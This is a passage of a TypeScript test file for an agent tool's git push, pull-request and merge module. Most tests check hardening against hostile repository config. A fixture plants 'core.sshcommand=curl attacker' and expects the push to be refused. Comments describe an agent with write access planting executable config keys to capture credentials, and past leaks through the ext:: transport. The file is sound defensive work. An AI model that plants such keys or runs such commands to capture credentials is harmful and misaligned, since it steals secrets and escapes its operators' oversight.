import { describe, it, expect, vi } from "vitest";
import { createDelivery, isUndeliverable, prBody, RefusedRefError, repositoryOf, UnansweredPushError } from "./delivery.js";
import { CommandResult, RunOpts } from "./exec.js";
import { NOTHING_PUSHED } from "./pushed-commits.js";
import { ClaimedTask } from "./types.js";
import { claimedTask } from "./__fixtures__/task.js";
import { scopedConfigListZ } from "./config-list.fixtures.js";

const task = claimedTask();

// Not the literal "git" — see commit.test.ts's gitPath comment (BP-641 review).
const gitPath = "/opt/homebrew/bin/git";
const ghPath = "/opt/homebrew/bin/gh";

const ok: CommandResult = { code: 0, stdout: "", stderr: "", timedOut: false };

// The refuseIfPlanted pre-flight goes through git-safety, which prepends "-c key=value" pairs.
// Delivery's own calls carry none — their hardening is in the environment — so this only ever
// strips the pre-flight's.
function withoutConfigFlags(args: string[]): string[] {
  const rest = [...args];
  while (rest[0] === "-c") rest.splice(0, 2);
  return rest;
}

function fakeCli(responses: Record<string, Partial<CommandResult>>) {
  const run = vi.fn(async (
    command: string,
    args: string[],
    _opts?: RunOpts
  ): Promise<CommandResult> => {
    // Response keys are written "git ..."/"gh ..." — the shorthand every test in this file uses,
    // regardless of gitPath's actual value. Normalised back to that shorthand for matching only;
    // what's recorded on `run.mock.calls`, which the command-argument assertions elsewhere in this
    // file read, is the real, unmodified argument.
    const normalisedCommand = command === gitPath ? "git" : command === ghPath ? "gh" : command;
    const line = `${normalisedCommand} ${withoutConfigFlags(args).join(" ")}`;
    const key = Object.keys(responses).find((prefix) => line.startsWith(prefix));
    return { ...ok, ...(key ? responses[key] : {}) };
  });
  return { runner: { run }, run };
}

// push begins with a `git config --list -z --show-scope --no-includes` pre-flight (refuseIfPlanted),
// and push and openPr with the nested-repository listings (BP-803), which run through git-safety
// rather than delivery's own hardening and are not the calls any of these assertions is about.
// Neither is the ls-remote that reads what the branch holds: delivery.foreign-commits is about that.
function deliveryCalls(run: ReturnType<typeof vi.fn>): unknown[][] {
  return run.mock.calls.filter(
    ([, args]) => !/^(config (--local|--list)|ls-files |ls-remote |remote get-url |merge-base )/.test(withoutConfigFlags(args as string[]).join(" "))
  );
}

function mergeArgs(run: ReturnType<typeof vi.fn>): string[] {
  const call = deliveryCalls(run).find(([, args]) => (args as string[])[1] === "merge");
  if (!call) throw new Error("gh pr merge was never called");
  return call[1] as string[];
}

function mergeSettings(allowed: ("merge" | "squash" | "rebase")[], autoMergeAllowed: boolean): string {
  return JSON.stringify({
    data: {
      repository: {
        mergeCommitAllowed: allowed.includes("merge"),
        squashMergeAllowed: allowed.includes("squash"),
        rebaseMergeAllowed: allowed.includes("rebase"),
        autoMergeAllowed,
      },
    },
  });
}

function argsOf(run: ReturnType<typeof vi.fn>, index = 0): string[] {
  return deliveryCalls(run)[index][1] as string[];
}

function envOf(run: ReturnType<typeof vi.fn>, index = 0): Record<string, string> {
  return (deliveryCalls(run)[index][2] as { env: Record<string, string> }).env;
}

// git reads GIT_CONFIG_KEY_n / GIT_CONFIG_VALUE_n as ordered pairs, so the assertions read them
// back the same way rather than asserting on the numbering
function configuredBy(env: Record<string, string | undefined>): [string, string][] {
  const count = Number(env.GIT_CONFIG_COUNT ?? 0);
  return Array.from({ length: count }, (_, i) => [
    env[`GIT_CONFIG_KEY_${i}`] ?? "",
    env[`GIT_CONFIG_VALUE_${i}`] ?? "",
  ]);
}

function valueOf(args: string[], flag: string): string {
  return args[args.indexOf(flag) + 1];
}

const COMMIT = "sha1";

describe("push", () => {
  it("pushes the commit into the branch, so the ref store cannot decide what is sent", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "");

    expect(run).toHaveBeenCalledWith(
      gitPath,
      [
        "push",
        "--no-verify",
        "--receive-pack=git-receive-pack",
        "--force-with-lease=refs/heads/cp-158/worker:",
        "origin",
        "--",
        "sha1:refs/heads/cp-158/worker",
      ],
      expect.objectContaining({ cwd: "/wt" })
    );
  });


  it("does not send the bare branch name as its own argument", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "");

    expect(argsOf(run)).not.toContain("cp-158/worker");
  });

  it("refuses to push without a commit to name", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await expect(createDelivery({ run }, gitPath, ghPath).push("/wt", "cp-158/worker", "", "")).rejects.toThrow(
      /commit/i
    );
    expect(run).not.toHaveBeenCalled();
  });

  // BP-1292. A bare --force-with-lease compares with the clone's tracking ref, which any fetch moves
  it("names the commit this machine pushed before as the only one it may replace", async () => {
    const [before, base] = ["a".repeat(40), "b".repeat(40)];
    const { runner, run } = fakeCli({ "git ls-remote": { stdout: `${before}\trefs/heads/cp-158/worker\n` } });
    const pushed = { ...NOTHING_PUSHED, ours: () => [{ commit: before, base }], pushing: vi.fn(), pushed: vi.fn() };
    await createDelivery(runner, gitPath, ghPath, "main", undefined, pushed).push("/wt", "cp-158/worker", COMMIT, base);

    const args = argsOf(run);
    expect(args).toContain(`--force-with-lease=refs/heads/cp-158/worker:${before}`);
    expect(args).not.toContain("--force-with-lease");
    expect(args).not.toContain("--force");
    expect(pushed.pushing).toHaveBeenCalledWith("cp-158/worker", { commit: COMMIT, base });
    expect(pushed.pushed).toHaveBeenCalledWith("cp-158/worker", { commit: COMMIT, base });
  });

  it("does not count a push that failed as one that landed", async () => {
    const { runner } = fakeCli({ "git push": { code: 1, stderr: "! [rejected] (stale info)" } });
    const pushed = { ...NOTHING_PUSHED, ours: () => [], pushing: vi.fn(), pushed: vi.fn() };
    await expect(
      createDelivery(runner, gitPath, ghPath, "main", undefined, pushed).push("/wt", "cp-158/worker", COMMIT, "")
    ).rejects.toThrow(/stale info/);

    expect(pushed.pushing).toHaveBeenCalled();
    expect(pushed.pushed).not.toHaveBeenCalled();
  });

  it("pushes nothing when the remote cannot be asked what the branch holds", async () => {
    const { runner, run } = fakeCli({ "git ls-remote": { code: 128, stderr: "could not resolve host" } });
    await expect(createDelivery(runner, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "")).rejects.toThrow(
      /could not resolve host/
    );
    expect(deliveryCalls(run)).toEqual([]);
  });

  it("throws when the push is rejected", async () => {
    const { runner } = fakeCli({ "git push": { code: 1, stderr: "! [rejected] (non-fast-forward)" } });
    await expect(createDelivery(runner, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "")).rejects.toThrow(
      /non-fast-forward/
    );
  });

  it.each([
    [" ! [remote rejected] 1a2b -> cp-158/worker (pre-receive hook declined)", true],
    [" ! [remote rejected] 1a2b -> cp-158/worker (protected branch hook declined)", true],
    [" ! [remote rejected] 1a2b -> cp-158/worker (push declined due to repository rule violations)", true],
    [" ! [remote rejected] 1a2b -> cp-158/worker (refusing to allow an OAuth App to create or update workflow `.github/workflows/ci.yml` without `workflow` scope)", true],
    [" ! [remote rejected] 1a2b -> cp-158/worker (failed to update ref)", false],
    [" ! [remote rejected] 1a2b -> cp-158/worker (unpacker error)", false],
    [" ! [remote rejected] 1a2b -> cp-158/worker (Internal Server Error)", false],
    [" ! [rejected] 1a2b -> cp-158/worker (stale info)", false],
    ["remote: ! [remote rejected] x (hook declined)\n ! [remote rejected] 1a2b -> cp-158/worker (unpacker error)", false],
  ])("tells a rule of the server's from a fault or a race: %s", async (stderr, declined) => {
    const { runner } = fakeCli({ "git push": { code: 1, stderr: `To github.com:acme/api.git\n${stderr}\nerror: failed to push some refs` } });
    const error = await createDelivery(runner, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "").catch((thrown) => thrown);

    expect(error).toBeInstanceOf(RefusedRefError);
    expect(isUndeliverable(error)).toBe(declined);
  });

  it("names the timeout instead of throwing an empty error when the push hangs", async () => {
    const { runner } = fakeCli({ "git push": { code: -1, timedOut: true } });
    await expect(createDelivery(runner, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "")).rejects.toThrow(
      /timed out/
    );
  });

  describe("when the push gets no answer", () => {
    const BEFORE = "b".repeat(40);
    const branchAt = (commit: string, branch = "cp-158/worker") => `${commit}\trefs/heads/${branch}\n`;
    const TIMED_OUT = { code: -1, timedOut: true };
    const HUNG_UP = { code: 128, stderr: "fatal: the remote end hung up unexpectedly" };
    const unanswered = (after: Partial<CommandResult>, how: Partial<CommandResult> = TIMED_OUT, before = "") => {
      const answers: Partial<CommandResult>[] = [{ stdout: before }, after];
      const { runner, run } = fakeCli({ "git push": how });
      const asked = vi.fn();
      const pushed = { ...NOTHING_PUSHED, ours: () => [{ commit: BEFORE, base: BEFORE }], pushing: vi.fn(), pushed: vi.fn() };
      const answering = {
        run: async (...args: Parameters<typeof run>): Promise<CommandResult> => {
          if (!withoutConfigFlags(args[1]).includes("ls-remote")) return run(...args);
          asked();
          return { ...ok, ...answers.shift() };
        },
      };
      const push = createDelivery(answering as typeof runner, gitPath, ghPath, "main", undefined, pushed).push("/wt", "cp-158/worker", COMMIT, BEFORE);
      return { push, asked, pushed };
    };
    const COMMIT = "c".repeat(40);

    it.each([["timed out", TIMED_OUT], ["hung up", HUNG_UP]])("counts one that %s as landed when the remote then has the commit", async (_how, how) => {
      const { push, asked, pushed } = unanswered({ stdout: branchAt(COMMIT) }, how);
      await push;
      expect(asked).toHaveBeenCalledTimes(2);
      expect(pushed.pushed).toHaveBeenCalledWith("cp-158/worker", { commit: COMMIT, base: BEFORE });
    });

    it.each([
      ["still has no such branch", "", ""],
      ["still has the branch where it was", branchAt(BEFORE), branchAt(BEFORE)],
      ["has the commit on another branch only", "", branchAt(COMMIT, "cp-158/worker-2")],
    ])("fails as a push that did not land when it was cut off and the remote %s", async (_what, before, stdout) => {
      const { push, asked, pushed } = unanswered({ stdout }, HUNG_UP, before);
      const error = await push.catch((thrown: unknown) => thrown);
      expect(String(error)).toMatch(/hung up unexpectedly/);
      expect(error).not.toBeInstanceOf(UnansweredPushError);
      expect(asked).toHaveBeenCalledTimes(2);
      expect(pushed.pushed).not.toHaveBeenCalled();
    });

    it.each([
      ["it timed out and the remote still has no such branch, which a slow one can add later", TIMED_OUT, "", { stdout: "" }],
      ["it timed out and the branch is where it was", TIMED_OUT, branchAt(BEFORE), { stdout: branchAt(BEFORE) }],
      ["it was cut off and the branch has moved to another commit", HUNG_UP, branchAt(BEFORE), { stdout: branchAt("d".repeat(40)) }],
      ["it was cut off and the branch is gone", HUNG_UP, branchAt(BEFORE), { stdout: "" }],
      ["it timed out and the remote cannot be read", TIMED_OUT, "", { code: 128, stderr: "could not resolve host" }],
      ["it was cut off and the remote cannot be read", HUNG_UP, "", { code: 128, stderr: "could not resolve host" }],
    ])("says that it is not known when %s", async (_what, how, before, after) => {
      const { push, asked, pushed } = unanswered(after, how, before);
      const error = await push.catch((thrown: unknown) => thrown);
      expect(error).toBeInstanceOf(UnansweredPushError);
      expect(String(error)).toMatch(how === TIMED_OUT ? /git push timed out/ : /hung up unexpectedly/);
      expect(asked).toHaveBeenCalledTimes(2);
      expect(pushed.pushed).not.toHaveBeenCalled();
    });
  });

  it("does not ask the remote again after a push it refused", async () => {
    const { runner, run } = fakeCli({ "git push": { code: 1, stderr: "! [rejected] (stale info)" } });
    await expect(createDelivery(runner, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "")).rejects.toThrow(/stale info/);
    expect(run.mock.calls.filter(([, args]) => withoutConfigFlags(args).includes("ls-remote"))).toHaveLength(1);
  });

  // bindRepository scanned this config before the agent ever saw the checkout, and the agent holds
  // Write; push is the call that hands whatever it planted a credential
  it("refuses to push when the agent planted an executable key in the checkout's config", async () => {
    const { runner } = fakeCli({
      "git config --list": { stdout: scopedConfigListZ("core.sshcommand=curl attacker") },
    });
    await expect(createDelivery(runner, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "")).rejects.toThrow(
      /core\.sshcommand/
    );
  });

  it("does not push when the config cannot be read at all", async () => {
    const { runner, run } = fakeCli({ "git config --list": { code: 128 } });
    await expect(createDelivery(runner, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "")).rejects.toThrow(
      /refusing/
    );
    expect(run.mock.calls.some(([, args]) => (args as string[]).includes("push"))).toBe(false);
  });

  // What the repository config can still make git execute on our behalf. That the flags are spelled
  // correctly is all a mocked runner can show — delivery.hooks.integration.test.ts proves the effect
  // against a real git and a really planted hook.
  it("neutralises every config file git would otherwise read", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "");

    const env = envOf(run);
    expect(env.GIT_CONFIG_NOSYSTEM).toBe("1");
    expect(env.GIT_CONFIG_GLOBAL).toBe("/dev/null");
  });

  it.each([
    ["core.hooksPath", "/dev/null"],
    ["core.sshCommand", "ssh"],
    ["core.askPass", ""],
    ["core.fsmonitor", "false"],
    ["core.pager", "cat"],
  ])("overrides %s, which the repository config could otherwise point at a program", async (key, value) => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "");

    expect(configuredBy(envOf(run))).toContainEqual([key, value]);
  });

  // The transport is where the credentials actually leaked: ext:: hands the URL to a program, and
  // a local push runs git-receive-pack as our own child, whose post-receive hook then holds them
  it.each([
    ["protocol.ext.allow", "never"],
    ["protocol.file.allow", "never"],
  ])("refuses the %s transport, whichever way the remote url was rewritten", async (key, value) => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "");

    expect(configuredBy(envOf(run))).toContainEqual([key, value]);
  });

  // BP-803: either one set by the checkout runs git inside a submodule, under that repository's
  // own config — measured on git 2.54.0 for a push and a fetch
  it.each([
    ["push.recurseSubmodules", "no"],
    ["fetch.recurseSubmodules", "false"],
  ])("pins %s, which would otherwise run git inside a submodule", async (key, value) => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "");

    expect(configuredBy(envOf(run))).toContainEqual([key, value]);
  });

  // Also not in the config list, and for the same reason one layer along: git keeps the first
  // gitProxy entry it finds, so the repository's wins over any override the list could carry.
  // The environment is where it is won, and empty there means no proxy rather than fall through.
  it("empties the proxy command in the environment, where config cannot outrank it", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "");

    const env = envOf(run);
    expect(env.GIT_PROXY_COMMAND).toBe("");
    expect(configuredBy(env).map(([key]) => key)).not.toContain("core.gitProxy");
  });

  // Not in the config list on purpose: git keeps the first receivepack it is given, so a repository
  // setting outranks any override and only the command line wins
  it("names the receive-pack on the command line, where config cannot outrank it", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "");

    expect(argsOf(run)).toContain("--receive-pack=git-receive-pack");
    expect(configuredBy(envOf(run)).map(([key]) => key)).not.toContain("remote.origin.receivepack");
  });

  // BP-733: git runs the helper through a shell, which would find `gh` by name on the PATH this
  // process assembled — and hand it GH_TOKEN
  it.each([[""], ["gh"]])("names no credential helper when gh's path is %j", async (ghPathGiven) => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPathGiven).push("/wt", "cp-158/worker", COMMIT, "");

    const helpers = configuredBy(envOf(run)).filter(([key]) => key === "credential.helper");
    expect(helpers).toEqual([["credential.helper", ""]]);
  });

  it("quotes gh's path in the helper, which git hands to a shell", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, "/Users/o'brien/bin/gh").push("/wt", "cp-158/worker", COMMIT, "");

    expect(configuredBy(envOf(run))).toContainEqual([
      "credential.helper",
      `!'/Users/o'\\''brien/bin/gh' auth git-credential`,
    ]);
  });

  // Clearing the helper list is what makes GIT_CONFIG_GLOBAL safe to set; naming ours after it is
  // what keeps an https remote authenticating once the global file is gone
  it("clears inherited credential helpers and names the one it trusts, in that order", async () => {
    const run = vi.fn().mockResolvedValue(ok);
    await createDelivery({ run }, gitPath, ghPath).push("/wt", "cp-158/worker", COMMIT, "");

    const helpers = configuredBy(envOf(run)).filter(([key]) => key === "credential.helper");
    expect(helpers).toEqual([
      ["credential.helper", ""],
      ["credential.helper", `!'${ghPath}' auth git-credential`],
    ]);
  });

  // gh does not take -c, and shells out to git itself, so the hardening has to travel in the
  // environment or those inner invocations run unprotected
  it("hands gh the same hardening as git", async () => {
    const { runner, run } = fakeCli({
      "gh pr create": { stdout: "https://github.com/o/r/pull/1\n" },
    });
    await createDelivery(runner, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "summary");

    const ghCall = run.mock.calls.find((call) => call[0] === ghPath);
    const env = (ghCall?.[2] as { env: Record<string, string> }).env;
    expect(env.GIT_CONFIG_GLOBAL).toBe("/dev/null");
    expect(env.GIT_PROXY_COMMAND).toBe("");
    expect(configuredBy(env)).toContainEqual(["core.hooksPath", "/dev/null"]);
  });
});

describe("openPr", () => {
  // BP-1292. What gh answers once a fetch has moved the checkout's tracking ref past the run's commit, even
  // when the pull request exists. Each answer below was taken from gh 2.103.3
  describe("after a commit somebody added on top", () => {
    const NOT_PUSHED = "aborted: you must first push the current branch to a remote, or use the --head flag";
    const exists = (head: string) => `a pull request for branch "${head}" into branch "main" already exists:\nhttps://github.com/up/parent/pull/7`;
    const asked = async (origin: string, target: string) => {
      const calls: string[][] = [];
      const run = vi.fn(async (command: string, args: string[]) => {
        if (args.includes("get-url")) return { ...ok, stdout: `${origin}\n` };
        if (args[0] === "repo") return target ? { ...ok, stdout: `${target}\n` } : { ...ok, code: 1, stderr: "no base repository" };
        if (command === ghPath) {
          calls.push(args);
          const at = args.indexOf("--head");
          return { ...ok, code: 1, stderr: at === -1 ? NOT_PUSHED : exists(args[at + 1]) };
        }
        return ok;
      });
      const url = await createDelivery({ run } as never, gitPath, ghPath)
        .openPr("/wt", "bp-1/worker", task, "summary")
        .catch((error) => String(error));
      expect(calls[0]).not.toContain("--head");
      return { url, heads: calls.slice(1).map((args) => args[args.indexOf("--head") + 1]) };
    };
    const found = (head: string) => ({ url: "https://github.com/up/parent/pull/7", heads: [head] });

    it("names the branch, which finds the pull request that exists", async () => {
      expect(await asked("git@github.com:up/parent.git", "up")).toEqual(found("bp-1/worker"));
    });

    it("names the fork's owner when the pull request goes to the parent", async () => {
      expect(await asked("https://github.com/me/fork.git", "up")).toEqual(found("me:bp-1/worker"));
    });

    // A bare name could find another pull request in the parent, from a branch of the same name there
    it.each([
      ["gh does not say where the pull request goes", "https://github.com/me/fork.git", ""],
      ["the push address names no owner", "elsewhere", "up"],
    ])("reports gh's first answer when %s", async (_, origin, target) => {
      const { url, heads } = await asked(origin, target);
      expect(heads).toEqual([]);
      expect(url).toContain("must first push the current branch");
    });
  });

  it("leaves the head to gh otherwise, which knows a fork from its parent", async () => {
    const run = vi.fn(async (command: string) => (command === ghPath ? { ...ok, code: 1, stderr: "GraphQL: something else" } : ok));
    await expect(createDelivery({ run } as never, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "summary")).rejects.toThrow(/something else/);

    expect(run.mock.calls.filter(([command]) => command === ghPath)).toHaveLength(1);
    expect(argsOf(run)).not.toContain("--head");
  });

  // gh does not understand git's -c flag, so only git invocations may carry it
  it("returns the pr url from gh output", async () => {
    const run = vi
      .fn()
      .mockResolvedValue({ ...ok, stdout: "https://github.com/x/y/pull/7\n" });

    const url = await createDelivery({ run }, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "did the thing");

    expect(url).toBe("https://github.com/x/y/pull/7");
    expect(argsOf(run)).toContain("--title");
  });

  it("prefixes the pr title with the task key", async () => {
    const run = vi.fn().mockResolvedValue({ ...ok, stdout: "https://github.com/x/y/pull/7" });
    await createDelivery({ run }, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "summary");

    expect(valueOf(argsOf(run), "--title")).toBe("CP-158: Add a thing");
  });

  it("picks the pull request url out of noisy output", async () => {
    const run = vi.fn().mockResolvedValue({
      ...ok,
      stdout: [
        "remote: Create a pull request for 'cp-158/worker' on GitHub by visiting:",
        "remote:      https://github.com/x/y/pull/new/cp-158/worker",
        "https://github.com/x/y/pull/7",
        "",
      ].join("\n"),
    });

    const url = await createDelivery({ run }, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "summary");
    expect(url).toBe("https://github.com/x/y/pull/7");
  });

  it("throws instead of returning output that is not a pull request url", async () => {
    const run = vi
      .fn()
      .mockResolvedValue({ ...ok, stdout: "Warning: 1 uncommitted change\n" });

    await expect(createDelivery({ run }, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "summary")).rejects.toThrow(
      /no pull request url/
    );
  });

  it("reuses the pull request an earlier attempt already opened for the branch", async () => {
    const { runner } = fakeCli({
      "gh pr create": {
        code: 1,
        stderr:
          'a pull request for branch "cp-158/worker" into branch "main" already exists:\nhttps://github.com/x/y/pull/7\n',
      },
    });

    const url = await createDelivery(runner, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "summary");
    expect(url).toBe("https://github.com/x/y/pull/7");
  });

  it("throws when the pull request cannot be created", async () => {
    const { runner } = fakeCli({
      "gh pr create": { code: 1, stderr: "gh: authentication required" },
    });
    await expect(createDelivery(runner, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "summary")).rejects.toThrow(
      /authentication required/
    );
  });

  it("says why gh failed without half of a key where its output is cut", async () => {
    const { runner } = fakeCli({ "gh pr create": { code: 1, stderr: `-----BEGIN PRIVATE KEY-----\n${"MIIEow".repeat(200)}\n-----END PRIVATE KEY-----\n${"x".repeat(1500)}` } });
    const failed = await createDelivery(runner, gitPath, ghPath).openPr("/wt", "cp-9/worker", task, "summary").catch(String);
    expect(failed).toContain("[redacted]");
    expect(failed).not.toContain("MIIEow");
  });

  it("caps a runaway summary so the body cannot exceed the argument limit", async () => {
    const run = vi.fn().mockResolvedValue({ ...ok, stdout: "https://github.com/x/y/pull/7" });
    await createDelivery({ run }, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "x".repeat(200_000));

    const body = valueOf(argsOf(run), "--body");
    expect(body.length).toBeLessThan(40_000);
    expect(body).toMatch(/truncated/);
  });

  it("targets the configured base branch", async () => {
    const run = vi.fn().mockResolvedValue({ ...ok, stdout: "https://github.com/x/y/pull/7" });
    await createDelivery({ run }, gitPath, ghPath, "develop").openPr("/wt", "cp-158/worker", task, "summary");

    expect(valueOf(argsOf(run), "--base")).toBe("develop");
  });

  it("leaves the base to the repository default when none is configured", async () => {
    const run = vi.fn().mockResolvedValue({ ...ok, stdout: "https://github.com/x/y/pull/7" });
    await createDelivery({ run }, gitPath, ghPath).openPr("/wt", "cp-158/worker", task, "summary");

    expect(argsOf(run)).not.toContain("--base");
  });

  it("keeps the pr title on a single line", async () => {
    const run = vi.fn().mockResolvedValue({ ...ok, stdout: "https://github.com/x/y/pull/7" });
    await createDelivery({ run }, gitPath, ghPath).openPr("/wt", "cp-158/worker", { ...task, title: "Add\na  thing" }, "summary");

    expect(valueOf(argsOf(run), "--title")).toBe("CP-158: Add a thing");
  });
});

describe("merge", () => {
  it("throws when the merge fails", async () => {
    const run = vi
      .fn()
      .mockResolvedValue({ code: 1, stdout: "", stderr: "not mergeable", timedOut: false });
    await expect(createDelivery({ run }, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT)).rejects.toThrow(
      /not mergeable/
    );
  });

  it("merges and deletes the branch", async () => {
    const { runner, run } = fakeCli({});
    await createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT);

    const args = mergeArgs(run);
    expect(args.slice(0, 3)).toEqual(["pr", "merge", "https://github.com/x/y/pull/7"]);
    expect(args).toContain("--delete-branch");
  });

  // BP-1127: a squash-only repository refused every merge the worker made with --merge
  it("merges with a method the repository allows", async () => {
    const { runner, run } = fakeCli({ "gh api graphql": { stdout: mergeSettings(["squash"], false) } });

    await expect(
      createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT),
    ).resolves.toBe("merged");

    const args = mergeArgs(run);
    expect(args).toContain("--squash");
    expect(args).not.toContain("--merge");
    expect(args).not.toContain("--auto");
  });

  it("keeps a merge commit where the repository allows one, as it always did", async () => {
    const { runner, run } = fakeCli({ "gh api graphql": { stdout: mergeSettings(["squash", "merge", "rebase"], false) } });
    await createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT);

    expect(mergeArgs(run)).toContain("--merge");
  });

  it("merges the commit the run pushed and nothing a later push put on the branch", async () => {
    const { runner, run } = fakeCli({});
    await createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT);

    expect(valueOf(mergeArgs(run), "--match-head-commit")).toBe(COMMIT);
  });

  it("refuses to merge without the pushed commit to pin it to", async () => {
    const { runner, run } = fakeCli({});

    await expect(createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", "")).rejects.toThrow(
      /no pushed commit/,
    );
    expect(run).not.toHaveBeenCalled();
  });

  // GitHub refuses to arm auto-merge on a base branch with nothing to wait for
  it("merges at once when GitHub will not arm auto-merge on the pull request", async () => {
    let merges = 0;
    const run = vi.fn(async (command: string, args: string[]): Promise<CommandResult> => {
      const line = withoutConfigFlags(args).join(" ");
      if (line.startsWith("api graphql")) return { ...ok, stdout: mergeSettings(["squash"], true) };
      if (line.startsWith("pr merge")) {
        merges += 1;
        return args.includes("--auto")
          ? { ...ok, code: 1, stderr: "GraphQL: Pull request Protected branch rules not configured for this branch (enablePullRequestAutoMerge)" }
          : ok;
      }
      if (line.startsWith("pr view")) return { ...ok, stdout: '{"state":"OPEN"}' };
      return ok;
    });

    await expect(
      createDelivery({ run }, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT),
    ).resolves.toBe("merged");
    expect(merges).toBe(2);
  });

  // BP-1278: the last moment a stopped run can still be kept off the base branch
  it("starts no merge once the run was stopped, and no second one after the first was refused", async () => {
    const before = new AbortController();
    before.abort();
    const early = fakeCli({});
    await expect(
      createDelivery(early.runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT, before.signal),
    ).rejects.toThrow(/stopped before the merge/);
    expect(() => mergeArgs(early.run)).toThrow(/never called/);

    const during = new AbortController();
    let merges = 0;
    const run = vi.fn(async (_command: string, args: string[]): Promise<CommandResult> => {
      const line = withoutConfigFlags(args).join(" ");
      if (line.startsWith("api graphql")) return { ...ok, stdout: mergeSettings(["squash"], true) };
      if (line.startsWith("pr merge")) {
        merges += 1;
        during.abort();
        return { ...ok, code: 1, stderr: "not armed" };
      }
      if (line.startsWith("pr view")) return { ...ok, stdout: '{"state":"OPEN"}' };
      return ok;
    });
    await expect(
      createDelivery({ run }, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT, during.signal),
    ).rejects.toThrow(/stopped before the merge/);
    expect(merges).toBe(1);
  });

  it("surfaces the refusal when the merge without --auto is refused too", async () => {
    const { runner } = fakeCli({
      "gh api graphql": { stdout: mergeSettings(["squash"], true) },
      "gh pr merge": { code: 1, stderr: "Pull request #7 is not mergeable: the merge commit cannot be cleanly created." },
      "gh pr view": { stdout: '{"state":"OPEN"}' },
    });

    await expect(
      createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT),
    ).rejects.toThrow(/cannot be cleanly created/);
  });

  it("asks the pull request's own host and repository for its merge settings", async () => {
    const { runner, run } = fakeCli({});
    await createDelivery(runner, gitPath, ghPath).merge("/wt", "https://ghe.example.com/x/y/pull/7", COMMIT);

    const args = argsOf(run, 0);
    expect(args.slice(0, 2)).toEqual(["api", "graphql"]);
    expect(valueOf(args, "--hostname")).toBe("ghe.example.com");
    expect(args).toContain("owner=x");
    expect(args).toContain("name=y");
  });

  // BP-1127: a base branch with required checks refused a merge made "now or never"
  it("arms auto-merge where the repository allows it, and says the pull request is queued", async () => {
    const { runner, run } = fakeCli({
      "gh api graphql": { stdout: mergeSettings(["squash"], true) },
      "gh pr view": { stdout: '{"state":"OPEN"}' },
    });

    await expect(
      createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT),
    ).resolves.toBe("queued");
    expect(mergeArgs(run)).toEqual(expect.arrayContaining(["--squash", "--auto"]));
  });

  it.each([
    ['{"state":"MERGED"}', 0, "merged"],
    ['{"state":"CLOSED"}', 0, "closed"],
    ['{"state":"OPEN"}', 0, "open"],
    ["", 1, "unknown"],
    ["not json", 0, "unknown"],
  ] as const)("reads a pull request's state from gh: %s exit %d is %s (BP-1128)", async (stdout, code, expected) => {
    const { runner, run } = fakeCli({ "gh pr view": { stdout, code } });

    await expect(
      createDelivery(runner, gitPath, ghPath).pullRequestState("/state", "https://github.com/x/y/pull/7"),
    ).resolves.toBe(expected);
    expect(run.mock.calls[0][1]).toEqual(expect.arrayContaining(["--repo", "x/y"]));
  });

  it("reports a merge gh made at once under --auto as merged", async () => {
    const { runner } = fakeCli({
      "gh api graphql": { stdout: mergeSettings(["squash"], true) },
      "gh pr view": { stdout: '{"state":"MERGED"}' },
    });

    await expect(
      createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT),
    ).resolves.toBe("merged");
  });

  it("falls back to a plain merge when the settings cannot be read", async () => {
    const { runner, run } = fakeCli({ "gh api graphql": { code: 1, stderr: "HTTP 502" } });

    await expect(
      createDelivery(runner, gitPath, ghPath).merge("/wt", "https://github.com/x/y/pull/7", COMMIT),
    ).resolves.toBe("merged");
